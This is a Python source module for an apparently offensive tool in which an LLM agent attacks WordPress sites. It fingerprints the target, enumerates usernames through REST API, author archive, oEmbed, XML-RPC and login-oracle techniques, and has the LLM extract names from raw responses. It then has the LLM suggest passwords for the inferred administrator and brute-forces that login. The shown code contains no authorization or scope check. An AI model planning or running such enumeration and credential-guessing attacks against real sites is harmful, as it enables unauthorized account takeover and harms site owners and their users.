"""The enumeration agent: fingerprint, then a planner/executor/summarizer loop.

The planner (LLM, or the deterministic null backend) chooses one action at a time
from the tools still available, the executor runs it, results merge into the report,
and the loop ends when the planner says ``finish`` or the step budget runs out. Any
LLM error falls back to the null backend for that single call, so a run never crashes
because the model misbehaved.
"""

from __future__ import annotations

from collections.abc import Callable

from .bruteforce import bruteforce_login, build_password_list
from .config import Config
from .fingerprint import fingerprint
from .http_client import WpHttp
from .llm.base import Action, LLMBackend, LLMError
from .llm.null_backend import NullBackend
from .models import Confidence, Report, User
from .techniques.author_archive import AuthorArchiveTechnique
from .techniques.base import Technique, TechniqueContext
from .techniques.login_oracle import LoginOracleTechnique
from .techniques.oembed import OembedTechnique
from .techniques.rest_api import RestApiTechnique
from .techniques.xmlrpc import XmlrpcTechnique

StepCallback = Callable[[int, Action], None]


def default_techniques() -> dict[str, Technique]:
    techs = [
        RestApiTechnique(),
        AuthorArchiveTechnique(),
        OembedTechnique(),
        XmlrpcTechnique(),
        LoginOracleTechnique(),
    ]
    return {t.name: t for t in techs}


class Agent:
    def __init__(
        self,
        cfg: Config,
        llm: LLMBackend,
        techniques: dict[str, Technique] | None = None,
        on_step: StepCallback | None = None,
    ) -> None:
        self.cfg = cfg
        self.llm = llm
        self.techniques = techniques if techniques is not None else default_techniques()
        self.on_step = on_step
        self._null = NullBackend()

    # -- public -------------------------------------------------------------
    def run(self) -> Report:
        http = WpHttp(self.cfg.target, timeout=self.cfg.timeout, verify_tls=self.cfg.verify_tls)
        report = Report(target=self.cfg.target)
        fingerprint(http, report)
        report.target = http.base_url  # reflect any canonical pin

        if not report.is_wordpress:
            report.summary = self._summarize(report)
            return report

        ctx = TechniqueContext(http=http, report=report)
        tried: set[str] = set()

        for step in range(1, self.cfg.max_steps + 1):
            tools = self._available_tools(report, tried)
            state = self._state(report, tried, step)
            action = self._plan(state, tools)
            if self.on_step:
                self.on_step(step, action)
            if action.tool == "finish":
                break
            self._execute(action.tool, ctx, http, report)
            tried.add(action.tool)

        report.summary = self._summarize(report)
        return report

    # -- planning -----------------------------------------------------------
    def _available_tools(self, report: Report, tried: set[str]) -> list[str]:
        tools = [name for name in self.techniques if name not in tried]
        if report.unparsed and "interpret_unstructured" not in tried:
            tools.append("interpret_unstructured")
        if report.admin_user() and "bruteforce_admin" not in tried:
            tools.append("bruteforce_admin")
        tools.append("finish")
        return tools

    def _plan(self, state: dict, tools: list[str]) -> Action:
        try:
            return self.llm.plan(state, tools)
        except LLMError as exc:
            # Fall back to the deterministic planner for this single decision.
            return self._null.plan({**state, "llm_error": str(exc)}, tools)

    def _state(self, report: Report, tried: set[str], step: int) -> dict:
        admin = report.admin_user()
        return {
            "step": step,
            "is_wordpress": report.is_wordpress,
            "wp_version": report.wp_version,
            "rest_state": report.rest_state,
            "permalinks": report.permalinks,
            "techniques_tried": sorted(tried),
            "users": [
                {"username": u.username, "confidence": str(u.confidence), "user_id": u.user_id}
                for u in report.users
            ],
            "admin_user": admin.username if admin else None,
            "bruteforced": report.bruteforce.attempted,
            "cracked": report.bruteforce.found,
            "has_unparsed": bool(report.unparsed),
        }

    # -- execution ----------------------------------------------------------
    def _execute(self, tool: str, ctx: TechniqueContext, http: WpHttp, report: Report) -> None:
        if tool in self.techniques:
            for user in self.techniques[tool].run(ctx):
                report.add_user(user)
            report.mark_technique(tool)
        elif tool == "interpret_unstructured":
            self._interpret(report)
        elif tool == "bruteforce_admin":
            self._bruteforce(http, report)

    def _interpret(self, report: Report) -> None:
        snippets, report.unparsed = report.unparsed[:], []
        total = 0
        for snippet in snippets:
            try:
                names = self.llm.interpret(snippet, hint="WordPress author/login names")
            except LLMError:
                names = self._null.interpret(snippet)
            for name in names:
                report.add_user(
                    User(
                        username=name,
                        confidence=Confidence.LOW,
                        sources=["interpret_unstructured"],
                        evidence=["extracted from an unstructured response via the LLM"],
                    )
                )
                total += 1
        report.mark_technique("interpret_unstructured")
        report.note(f"interpret_unstructured: recovered {total} name(s) from unstructured data")

    def _bruteforce(self, http: WpHttp, report: Report) -> None:
        admin = report.admin_user()
        if not admin:
            report.note("bruteforce: no admin user identified; skipping")
            return
        if not any(r.lower() == "administrator" for r in admin.roles):
            report.note(
                f"bruteforce: targeting '{admin.username}' as the likely admin "
                "(role not confirmable anonymously; inferred from user id 1)"
            )
        info = {
            "username": admin.username,
            "names": [u.display_name or u.username for u in report.users],
            "wp_version": report.wp_version,
        }
        try:
            suggested = self.llm.suggest_passwords(info)
        except LLMError:
            suggested = self._null.suggest_passwords(info)
        passwords = build_password_list(self.cfg.extra_passwords, suggested, self.cfg.max_attempts)
        report.bruteforce = bruteforce_login(http, report, admin.username, passwords)
        report.mark_technique("bruteforce_admin")

    # -- summary ------------------------------------------------------------
    def _summarize(self, report: Report) -> str:
        try:
            return self.llm.summarize(report.to_dict())
        except LLMError:
            return self._null.summarize(report.to_dict())
